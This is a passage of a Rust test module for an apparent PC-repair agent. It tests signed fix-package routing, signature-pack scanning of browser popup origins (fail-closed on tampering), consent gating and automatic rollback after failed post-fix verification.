    let mut cache = crate::cache::PackageCache::new(tmp.path()).unwrap();
    let pkg_id = "com.justfixit.security.firewall-and-smartscreen.restore";
    let raw = serde_json::json!({
      "jfx_version": "1.0",
      "package_id": pkg_id,
      "version": "1.0.0",
      "metadata": {
        "name": "Restore Host Policy Defaults",
        "description": "settings policy defaults broken local host panel disabled",
        "category": "security",
        "platform": ["macos", "windows", "linux"],
        "tags": ["policy", "defaults", "host", "panel", "disabled"]
      },
      "diagnostics": {
        "detection_rules": ["CHECK_FILE '/nonexistent/host-policy-check'"],
        "applies_when": "ANY"
      },
      "execution": {
        "steps": [{ "step": 1, "action": "LOG 'restored'", "on_fail": "ABORT" }]
      },
      "rollback": { "steps": [] }
    });
    let (bytes, trusted_hex, pubkey_bytes) = sign_test_wire_package(raw);
    cache
      .save_package(pkg_id, "1.0.0", 1, &[], &[], &bytes)
      .unwrap();

    // Seed an isolated FTS5 index with our signed security package plus 3
    // unrelated filler packages so SQLite FTS5 BM25 IDF scores are positive.
    let pkg_dir = tmp.path().join("idx-pkgs");
    std::fs::create_dir_all(&pkg_dir).unwrap();
    std::fs::write(pkg_dir.join("pkg.json"), &bytes).unwrap();
    for (idx_i, (fid, topic)) in [
      ("com.test.filler.printer", "printer spooler paper queue"),
      ("com.test.filler.audio", "speakers microphone audio volume"),
      (
        "com.test.filler.display",
        "monitor screen resolution refresh",
      ),
    ]
    .iter()
    .enumerate()
    {
      let filler = serde_json::json!({
        "jfx_version": "1.0",
        "package_id": fid,
        "version": "1.0.0",
        "metadata": {
          "name": topic,
          "description": topic,
          "category": "other",
          "platform": ["macos", "windows", "linux"],
          "tags": topic.split_whitespace().collect::<Vec<_>>()
        },
        "diagnostics": { "detection_rules": [], "applies_when": "ANY" },
        "execution": { "steps": [{ "step": 1, "action": "LOG 'ok'", "on_fail": "ABORT" }] },
        "rollback": { "steps": [] }
      });
      std::fs::write(
        pkg_dir.join(format!("filler-{idx_i}.json")),
        serde_json::to_vec(&filler).unwrap(),
      )
      .unwrap();
    }
    let corpus = justfixit_rag::CorpusBuilder::open_in_memory().unwrap();
    let indexed = justfixit_rag::index_jfx_packages(&corpus, &pkg_dir).unwrap();
    assert!(
      indexed >= 4,
      "expected test packages to be indexed, got {indexed}"
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig {
        rag_match_threshold: 0.1,
        ..Default::default()
      },
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      Some(Box::new(
        crate::routing::rag_provider::SqliteRagProvider::new(corpus),
      )),
    );

    // Caller omits backup_scope (`None`) and supplies neutral category/title/symptoms.
    let gates = crate::agent::executor::ExecutionGates::new(
      Some(crate::safety::kill_switch::KillSwitch::new(tmp.path())),
      crate::agent::executor::ConsentGate::token("tok".into(), "tok".into()),
    )
    .with_optional_backup_scope(None);
    let ctx = crate::agent::fix_flow::BackupScopeContext {
      category: "other",
      title: "Slow PC",
      summary: "settings policy defaults broken local host panel disabled",
    };

    let resp = discover_and_fix_dispatch_with_context(
      &router,
      &cache,
      &["settings policy defaults broken local host panel disabled".to_string()],
      std::env::consts::OS,
      &crate::agent::fix_flow::TrustContext {
        trusted_key_hex: &trusted_hex,
        executor_pubkey: &pubkey_bytes,
      },
      &gates,
      Some(&ctx),
      true,
      serde_json::json!(12),
    )
    .await;

    let result = resp
      .result
      .unwrap_or_else(|| panic!("discover_and_fix must succeed, got error: {:?}", resp.error));
    assert_eq!(result["outcome"], "executed");
    assert_eq!(result["fix_package_id"], pkg_id);
    assert_eq!(
      result["backup_scope"], "skip_malware_safe",
      "discover_and_fix must resolve skip_malware_safe post-routing from verified signed package metadata"
    );
  }

  /// IPC `scan` and `diagnose` responses expose matched active
  /// signature-pack findings with verified `fix_package_id`, enforce
  /// domain-boundary matching, mint zero consent tokens, and fail closed on
  /// tampered packs without crashing.
  #[test]
  fn ipc_scan_and_diagnose_surface_signature_matches_and_fail_closed_on_tamper() {
    use crate::cache::{
      IndicatorKind, RolloutRing, SIGPACK_SIG_DOMAIN, SignaturePack, SignatureRule,
      encode_signature_pack, save_verified_signature_pack,
    };
    use ed25519_dalek::{Signer, SigningKey};
    use sha2::{Digest, Sha256};

    let key = SigningKey::generate(&mut rand::rngs::OsRng);
    let pk_hex: String = key
      .verifying_key()
      .to_bytes()
      .iter()
      .map(|b| format!("{b:02x}"))
      .collect();
    let dir = tempfile::tempdir().unwrap();
    let packs_dir = dir.path().join("cache").join("signature-packs");

    let pkg_id = "com.justfixit.browser.popup-notifications.chrome-reset";
    // Save signed JFX package into local cache so `catalog_verified` becomes true
    let mut pkg_body = serde_json::json!({
      "jfx_version": "1.0",
      "package_id": pkg_id,
      "version": "1.0.0",
      "metadata": {
        "name": "Reset Chrome Popups",
        "description": "Stops Chrome notification spam",
        "author": "justfixit.ai",
        "platform": ["windows", "macos", "linux"],
        "category": "browser",
        "tags": ["chrome", "popup"]
      },
      "diagnostics": { "detection_rules": [] },
      "execution": { "steps": [] },
      "rollback": { "steps": [] }
    });
    let content_hash = justfixit_jfx::recompute_content_hash(&pkg_body).unwrap();
    let pkg_sig: String = key
      .sign(content_hash.as_bytes())
      .to_bytes()
      .iter()
      .map(|b| format!("{b:02x}"))
      .collect();
    pkg_body.as_object_mut().unwrap().insert(
      "signatures".into(),
      serde_json::json!({
        "platform": { "signer": "justfixit.ai", "signature": pkg_sig, "certificate": "cert" },
        "content_hash": content_hash
      }),
    );
    let mut cache = crate::cache::PackageCache::new(dir.path()).unwrap();
    cache
      .save_package(
        pkg_id,
        "1.0.0",
        1,
        &[],
        &[],
        &serde_json::to_vec_pretty(&pkg_body).unwrap(),
      )
      .unwrap();

    let pack = SignaturePack {
      schema_version: 1,
      pack_id: "ipc-annoyware".into(),
      version: "2026.12.06".into(),
      sequence: 1,
      rules: vec![SignatureRule {
        id: "annoyware.evil.origin".into(),
        category: "annoyware".into(),
        severity: "high".into(),
        description: "Blocks evil.com popup origin".into(),
        pattern: "evil.com".into(),
        recommended_package_id: Some(pkg_id.into()),
        indicator_kind: Some(IndicatorKind::BrowserOrigin),
      }],
    };
    let gz = encode_signature_pack(&pack).unwrap();
    let hash = format!(
      "sha256:{}",
      Sha256::digest(&gz)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect::<String>()
    );
    let mut sig_msg = Vec::with_capacity(SIGPACK_SIG_DOMAIN.len() + gz.len());
    sig_msg.extend_from_slice(SIGPACK_SIG_DOMAIN);
    sig_msg.extend_from_slice(&gz);
    let sig_hex: String = key
      .sign(&sig_msg)
      .to_bytes()
      .iter()
      .map(|b| format!("{b:02x}"))
      .collect();
    save_verified_signature_pack(
      &packs_dir,
      &pack.pack_id,
      &pack.version,
      &hash,
      &gz,
      sig_hex.as_bytes(),
      std::slice::from_ref(&pk_hex),
    )
    .unwrap();

    // 1. Scan IPC response surfaces matched problem + verified catalog_verified=true + zero consent tokens
    let base_scan = crate::scanner::ScanResult {
      diagnostic_id: "scan-12345678".into(),
      issues_found: 0,
      issues: vec![],
      checks_run: vec![],
      scan_duration_ms: 5,
    };
    let sig_ctx = SignatureEvalContext {
      base_dir: Some(dir.path()),
      device_ring: RolloutRing::Production,
      trusted_pubkeys_hex: std::slice::from_ref(&pk_hex),
    };
    let resp = build_scan_response_with_signature_packs(
      serde_json::json!(1),
      base_scan,
      sig_ctx,
      &["https://sub.evil.com:443/sw.js".into()],
    );
    let body = resp.result_value().unwrap();
    assert_eq!(body["issues_found"], 1);
    assert_eq!(body["signature_pack_status"]["status"], "ok");
    assert_eq!(body["signature_matches"].as_array().unwrap().len(), 1);
    assert_eq!(body["signature_matches"][0]["catalog_verified"], true);
    assert_eq!(body["signature_matches"][0]["fix_package_id"], pkg_id);
    assert_eq!(body["problems"][0]["fix_package_id"], pkg_id);
    assert!(body["consent_tokens"].as_object().unwrap().is_empty());

    // 2. Domain false-positive inputs produce zero matches
    let fp_scan = crate::scanner::ScanResult {
      diagnostic_id: "scan-fp000001".into(),
      issues_found: 0,
      issues: vec![],
      checks_run: vec![],
      scan_duration_ms: 5,
    };
    let fp_resp = build_scan_response_with_signature_packs(
      serde_json::json!(2),
      fp_scan,
      sig_ctx,
      &[
        "https://notevil.com/path".into(),
        "evil.com.internal".into(),
        "/tmp/evil.com.txt".into(),
      ],
    );
    let fp_body = fp_resp.result_value().unwrap();
    assert_eq!(fp_body["issues_found"], 0);
    assert!(fp_body["signature_matches"].as_array().unwrap().is_empty());

    // 3. Tampered pack fails closed in `diagnose` without erroring out the IPC call
    std::fs::write(packs_dir.join("ipc-annoyware.jfxsig.gz"), b"tampered").unwrap();
    let state = crate::SystemState {
      id: uuid::Uuid::new_v4(),
      collected_at: chrono::Utc::now(),
      os_info: crate::OsInfo {
        name: "TestOS".into(),
        version: "1.0".into(),
        arch: "x86_64".into(),
        hostname: "host".into(),
      },
      cpu: crate::CpuMetrics {
        usage_percent: 5.0,
        core_count: 4,
        frequency_mhz: 2000,
      },
      memory: crate::MemoryMetrics {
        total_bytes: 8_000_000_000,
        used_bytes: 2_000_000_000,
        available_bytes: 6_000_000_000,
        usage_percent: 25.0,
      },
      disks: vec![],
      network: vec![],
      processes: vec![],
      services: vec![],
    };
    let diag_resp = build_diagnose_response_with_signature_packs(
      serde_json::json!(3),
      "diag-tampered".into(),
      &state,
      vec![],
      sig_ctx,
      &["https://evil.com".into()],
    );
    let diag_body = diag_resp.result_value().unwrap();
    assert_eq!(
      diag_body["signature_pack_status"]["status"],
      "failed_closed"
    );
    assert!(
      diag_body["signature_matches"]
        .as_array()
        .unwrap()
        .is_empty()
    );
    assert!(diag_body["problems"].as_array().unwrap().is_empty());
    assert!(diag_body["consent_tokens"].as_object().unwrap().is_empty());
  }

  /// Canonicalize a temp test directory so macOS `/var` -> `/private/var`
  /// symlinks resolve cleanly while stripping Windows `\\?\` verbatim prefixes
  /// so JFX path normalization accepts the path cross-platform.
  fn canonical_test_root(path: &std::path::Path) -> std::path::PathBuf {
    let canon = std::fs::canonicalize(path).unwrap();
    let text = canon.to_string_lossy();
    match text.strip_prefix(r"\\?\") {
      Some(stripped) => std::path::PathBuf::from(stripped),
      None => canon,
    }
  }

  /// Helper building a schema-valid signed Wire JFX 1.0 package cached in
  /// `base_dir` that updates `target_file` via `MODIFY_CONFIG`, returning
  /// `(cache, pubkey_hex, FixPlan::Package, consent_token)`.
  fn setup_signed_modify_config_plan(
    base_dir: &std::path::Path,
    package_id: &str,
    problem_id: &str,
    target_file: &std::path::Path,
    step_on_fail: &str,
  ) -> (crate::cache::PackageCache, String, FixPlan, String) {
    use ed25519_dalek::{Signer, SigningKey};
    use sha2::{Digest, Sha256};

    let signing_key = SigningKey::from_bytes(&[0x5Au8; 32]);
    let pubkey_hex: String = signing_key
      .verifying_key()
      .to_bytes()
      .iter()
      .map(|b| format!("{b:02x}"))
      .collect();
    let raw_target = target_file.to_string_lossy();
    let target_str = raw_target
      .strip_prefix(r"\\?\")
      .unwrap_or(&raw_target)
      .replace('\\', "/");

    let mut raw = serde_json::json!({
      "jfx_version": "1.0",
      "package_id": package_id,
      "version": "1.0.0",
      "metadata": {
        "name": "Update Test Config",
        "description": "Updates a test configuration file",
        "author": "test-author",
        "platform": ["macos", "windows", "linux"],
        "category": "system",
        "risk_level": "low",
        "estimated_time_minutes": 1,
        "requires_reboot": false,
        "tags": ["config"]
      },
      "diagnostics": {
        "detection_rules": [format!("CHECK_FILE exists '{target_str}' == true")],
        "applies_when": "ANY"
      },
      "prerequisites": [],
      "execution": {
        "steps": [
          {
            "step": 1,
            "op": format!("MODIFY_CONFIG '{target_str}' 'mode' 'after'"),
            "on_fail": step_on_fail
          }
        ]
      },
      "rollback": {
        "steps": [
          {
            "step": 1,
            "op": format!("MODIFY_CONFIG '{target_str}' 'mode' 'before'"),
            "on_fail": "CONTINUE"
          }
        ]
      },
      "verification": {
        "success_criteria": [format!("CHECK_FILE exists '{target_str}' == true")]
      }
    });

    let content_hash = justfixit_jfx::recompute_content_hash(&raw).unwrap();
    let sig_hex: String = signing_key
      .sign(content_hash.as_bytes())
      .to_bytes()
      .iter()
      .map(|b| format!("{b:02x}"))
      .collect();
    raw["signatures"] = serde_json::json!({
      "content_hash": content_hash,
      "platform": {
        "signer": "test-signer",
        "signature": sig_hex
      }
    });
    let validation = justfixit_jfx::validator::validate_package(&raw).unwrap();
    assert!(
      validation.is_valid,
      "test fixture must be a schema-valid JFX 1.0 package: {:?}",
      validation.errors
    );
    let pkg_bytes = serde_json::to_vec(&raw).unwrap();
    let pkg_sha256 = format!("{:x}", Sha256::digest(&pkg_bytes));

    let mut cache = crate::cache::PackageCache::new(base_dir).unwrap();
    cache
      .save_package(
        package_id,
        "1.0.0",
        1,
        &[
          "macos".to_string(),
          "windows".to_string(),
          "linux".to_string(),
        ],
        &["x86_64".to_string(), "aarch64".to_string()],
        &pkg_bytes,
      )
      .unwrap();

    let loaded = justfixit_jfx::load_verified(&pkg_bytes, &pubkey_hex).unwrap();
    let plan = FixPlan::Package {
      fix_package_id: package_id.to_string(),
      package_sha256: pkg_sha256,
      proposal: ai_fix::ProposedFix {
        issue_id: problem_id.to_string(),
        summary: "Update test config".into(),
        steps: vec![],
        risk_level: ai_fix::RiskLevel::Low,
        requires_admin: false,
        diagnosis: "Test configuration mismatch".into(),
        confidence: 1.0,
        source: "jfx_package".into(),
        jfx_package: Some(loaded),
        execute_as_wire_jfx: true,
      },
    };
    (cache, pubkey_hex, plan, generate_consent_token())
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_triggers_on_confirmed_verification_failed_and_restores_file() {
    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("app.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    let problem_id = "cfg-mismatch-auto-rb";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.test.config.autorollback",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "Config mismatch".into(),
      description: "Test config issue".into(),
      category: "configuration".into(),
      evidence: vec![],
      fix_package_id: Some("com.test.config.autorollback".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan,
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(1),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "failed");
    assert_eq!(body["rolled_back"], true);
    assert_eq!(body["success"], false);
    assert!(
      body["snapshot_name"].is_null(),
      "consumed undo handle must be cleared after successful auto-rollback, got: {}",
      body["snapshot_name"]
    );
    assert!(body["auto_rollback_error"].is_null());
    assert!(
      body["verification_note"]
        .as_str()
        .unwrap_or("")
        .contains("Auto-rolled back after post-fix verification confirmed issue persisted."),
      "expected auto-rollback note, got: {}",
      body["verification_note"]
    );
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=before\n",
      "file must be restored to pre-fix state after automatic rollback"
    );
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_does_not_trigger_on_verification_pending() {
    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("pending.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    // `logerr-*` issues always yield Verification::Pending.
    let problem_id = "logerr-test-pending-no-rollback";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.test.config.pending",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "Pending log issue".into(),
      description: "Log window issue".into(),
      category: "logs".into(),
      evidence: vec![],
      fix_package_id: Some("com.test.config.pending".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan,
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(2),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "pending");
    assert_eq!(body["rolled_back"], false);
    assert_eq!(body["success"], true);
    assert!(body["auto_rollback_error"].is_null());
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=after\n",
      "Verification::Pending must NOT roll back the applied fix"
    );
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_does_not_trigger_for_history_window_issue_prefixes() {
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );

    for problem_id in [
      "evtlog-system-1001",
      "wer-appcrash-demo",
      "crash-safari-recent",
      "journal-systemd-err",
    ] {
      assert_eq!(
        PostFixVerificationMode::for_issue(problem_id, &[]),
        PostFixVerificationMode::HistoricalWindowPending,
        "{problem_id} must be classified as a historical log/crash window issue"
      );

      let tmp_home = tempfile::TempDir::new().unwrap();
      let home_root = canonical_test_root(tmp_home.path());
      let base_dir = home_root.join(".justfixit");
      std::fs::create_dir_all(&base_dir).unwrap();
      let target_file = home_root.join("history.conf");
      std::fs::write(&target_file, "mode=before\n").unwrap();

      let pkg_id = format!("com.test.history.{}", problem_id.replace('-', "."));
      let (cache, pubkey_hex, plan, token) =
        setup_signed_modify_config_plan(&base_dir, &pkg_id, problem_id, &target_file, "ROLLBACK");
      let problem = ProblemParams {
        problem_id: problem_id.into(),
        title: "Historical log issue".into(),
        description: "Recent history entry".into(),
        category: "logs".into(),
        evidence: vec![],
        fix_package_id: Some(pkg_id),
      };
      let pid_owned = problem_id.to_string();
      let rescan = move |_cat: &str| vec![pid_owned.clone()];
      let ctx = FixContext {
        router: &router,
        cache: Some(&cache),
        trusted_key_hex: Some(&pubkey_hex),
        rotation_keys: &[],
        base_dir: Some(&base_dir),
        dry_run: false,
        rescan: Some(&rescan),
        minecraft_instance: None,
        ai_llm: None,
      };

      let resp = approve_and_execute_fix_with_plan(
        &problem,
        plan,
        &token,
        crate::agent::snapshot::BackupScope::TargetedFiles,
        false,
        &ctx,
        serde_json::json!(20),
      )
      .await;
      assert!(!resp.is_error(), "{problem_id}: {:?}", resp.error);
      let body = resp.result.expect("success payload");
      assert_eq!(body["verification"], "pending", "{problem_id}");
      assert_eq!(body["rolled_back"], false, "{problem_id}");
      assert_eq!(body["success"], true, "{problem_id}");
      assert_eq!(
        std::fs::read_to_string(&target_file).unwrap(),
        "mode=after\n",
        "{problem_id} must NOT auto-rollback"
      );
    }
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_does_not_trigger_for_skip_malware_safe_or_malware_risk() {
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );

    for (case_name, scope, malware_risk) in [
      (
        "skip_malware_safe_scope",
        crate::agent::snapshot::BackupScope::SkipMalwareSafe,
        false,
      ),
      (
        "malware_risk_flag",
        crate::agent::snapshot::BackupScope::TargetedFiles,
        true,
      ),
    ] {
      let tmp_home = tempfile::TempDir::new().unwrap();
      let home_root = canonical_test_root(tmp_home.path());
      let base_dir = home_root.join(".justfixit");
      std::fs::create_dir_all(&base_dir).unwrap();
      let target_file = home_root.join("malware.conf");
      std::fs::write(&target_file, "mode=before\n").unwrap();

      let problem_id = format!("sec-{case_name}");
      let pkg_id = format!("com.test.security.{case_name}");
      let (cache, pubkey_hex, plan, token) =
        setup_signed_modify_config_plan(&base_dir, &pkg_id, &problem_id, &target_file, "ROLLBACK");
      let problem = ProblemParams {
        problem_id: problem_id.clone(),
        title: "Security issue".into(),
        description: "Malware cleanup".into(),
        category: "security".into(),
        evidence: vec![],
        fix_package_id: Some(pkg_id),
      };
      let pid_clone = problem_id.clone();
      let rescan = move |_cat: &str| vec![pid_clone.clone()];
      let ctx = FixContext {
        router: &router,
        cache: Some(&cache),
        trusted_key_hex: Some(&pubkey_hex),
        rotation_keys: &[],
        base_dir: Some(&base_dir),
        dry_run: false,
        rescan: Some(&rescan),
        minecraft_instance: None,
        ai_llm: None,
      };

      let resp = approve_and_execute_fix_with_plan(
        &problem,
        plan,
        &token,
        scope,
        malware_risk,
        &ctx,
        serde_json::json!(3),
      )
      .await;
      assert!(
        !resp.is_error(),
        "{case_name}: unexpected RPC error: {:?}",
        resp.error
      );
      let body = resp.result.expect("success payload");
      assert_eq!(body["verification"], "failed", "{case_name}");
      assert_eq!(
        body["rolled_back"], false,
        "{case_name} must NOT auto-rollback"
      );
      assert_eq!(body["success"], true, "{case_name}");
      assert_eq!(
        std::fs::read_to_string(&target_file).unwrap(),
        "mode=after\n",
        "{case_name}: applied security change must NOT be reverted"
      );
    }
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_respects_package_policy_opt_out() {
    // Missing or empty rollback.steps -> deny
    assert!(!wire_package_permits_auto_rollback(&serde_json::json!({
      "execution": { "steps": [{ "step": 1, "op": "FLUSH_DNS", "on_fail": "ROLLBACK" }] },
      "rollback": { "steps": [] }
    })));
    // All execution steps CONTINUE / LOG_WARNING -> deny
    assert!(!wire_package_permits_auto_rollback(&serde_json::json!({
      "execution": {
        "steps": [
          { "step": 1, "op": "FLUSH_DNS", "on_fail": "CONTINUE" },
          { "step": 2, "op": "LOG 'done'", "on_fail": "LOG_WARNING" }
        ]
      },
      "rollback": { "steps": [{ "step": 1, "op": "LOG 'ok'", "on_fail": "CONTINUE" }] }
    })));
    // At least one execution step with ROLLBACK / ABORT + non-empty rollback.steps -> permit
    assert!(wire_package_permits_auto_rollback(&serde_json::json!({
      "execution": {
        "steps": [
          { "step": 1, "op": "LOG 'start'", "on_fail": "CONTINUE" },
          { "step": 2, "op": "FLUSH_DNS", "on_fail": "ABORT" }
        ]
      },
      "rollback": { "steps": [{ "step": 1, "op": "LOG 'ok'", "on_fail": "CONTINUE" }] }
    })));

    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("optout.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    // 100% schema-valid JFX 1.0 package whose execution step uses `on_fail: "CONTINUE"`.
    let problem_id = "cfg-policy-optout";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.test.config.optout",
      problem_id,
      &target_file,
      "CONTINUE",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "Config opt-out".into(),
      description: "Test opt-out policy".into(),
      category: "configuration".into(),
      evidence: vec![],
      fix_package_id: Some("com.test.config.optout".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan,
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(4),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "failed");
    assert_eq!(body["rolled_back"], false);
    assert_eq!(body["success"], true);
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=after\n"
    );
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn auto_rollback_failure_records_error_cleanly_without_panicking() {
    let tmp_home = tempfile::TempDir::new().unwrap();
    let base_dir = tmp_home.path().join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let ctx = FixContext {
      router: &router,
      cache: None,
      trusted_key_hex: None,
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: None,
      minecraft_instance: None,
      ai_llm: None,
    };
    let plan = FixPlan::Ai(ai_fix::ProposedFix {
      issue_id: "broken-undo-issue".into(),
      summary: "Test fix".into(),
      steps: vec![],
      risk_level: ai_fix::RiskLevel::Low,
      requires_admin: false,
      diagnosis: "Test".into(),
      confidence: 1.0,
      source: "ai".into(),
      jfx_package: None,
      execute_as_wire_jfx: false,
    });
    let mut run = FixRun {
      success: true,
      steps_completed: 1,
      steps_total: 1,
      error: None,
      // Point at a non-existent handle so rollback fails cleanly without touching real OS snapshots.
      snapshot_name: Some("jfx-backup-nonexistent-session-for-test".into()),
      changed_paths: vec![],
      rolled_back: false,
    };
    let mut verification_note = STILL_DETECTED_NOTE.to_string();

    let rb_err = maybe_auto_rollback_on_verification_failure(
      "broken-undo-issue",
      "none",
      &plan,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      Verification::Failed,
      &mut verification_note,
      &mut run,
    )
    .await;

    assert!(
      !run.rolled_back,
      "failed rollback must keep rolled_back=false"
    );
    assert!(
      rb_err.is_some(),
      "failed rollback must surface auto_rollback_error"
    );
    assert!(
      run
        .error
        .as_deref()
        .is_some_and(|e| e.contains("auto-rollback failed:")),
      "run.error must record auto-rollback failure, got: {:?}",
      run.error
    );
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn macos_wifi_disconnects_is_pending_and_never_auto_rolled_back() {
    assert_eq!(
      PostFixVerificationMode::for_issue("macos-wifi-disconnects", &[]),
      PostFixVerificationMode::HistoricalWindowPending
    );

    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("wifi.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    let problem_id = "macos-wifi-disconnects";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.generic.macos-wifi.fix",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "Wi-Fi keeps disconnecting".into(),
      description: "Historical 1h Wi-Fi disconnect window".into(),
      category: "network".into(),
      evidence: vec!["12 com.apple.wifi disassociate/deauth events in 1h".into()],
      fix_package_id: Some("com.generic.macos-wifi.fix".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan.clone(),
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(101),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "pending");
    assert_eq!(body["rolled_back"], false);
    assert_eq!(body["success"], true);
    assert!(body["auto_rollback_error"].is_null());
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=after\n"
    );

    // Defense-in-depth: even if `Verification::Failed` were passed directly,
    // `maybe_auto_rollback_on_verification_failure` refuses to roll back.
    let mut run = FixRun {
      success: true,
      steps_completed: 1,
      steps_total: 1,
      error: None,
      snapshot_name: Some("dummy-snap".into()),
      changed_paths: vec![],
      rolled_back: false,
    };
    let mut note = STILL_DETECTED_NOTE.to_string();
    let rb_err = maybe_auto_rollback_on_verification_failure(
      problem_id,
      "com.generic.macos-wifi.fix",
      &plan,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      Verification::Failed,
      &mut note,
      &mut run,
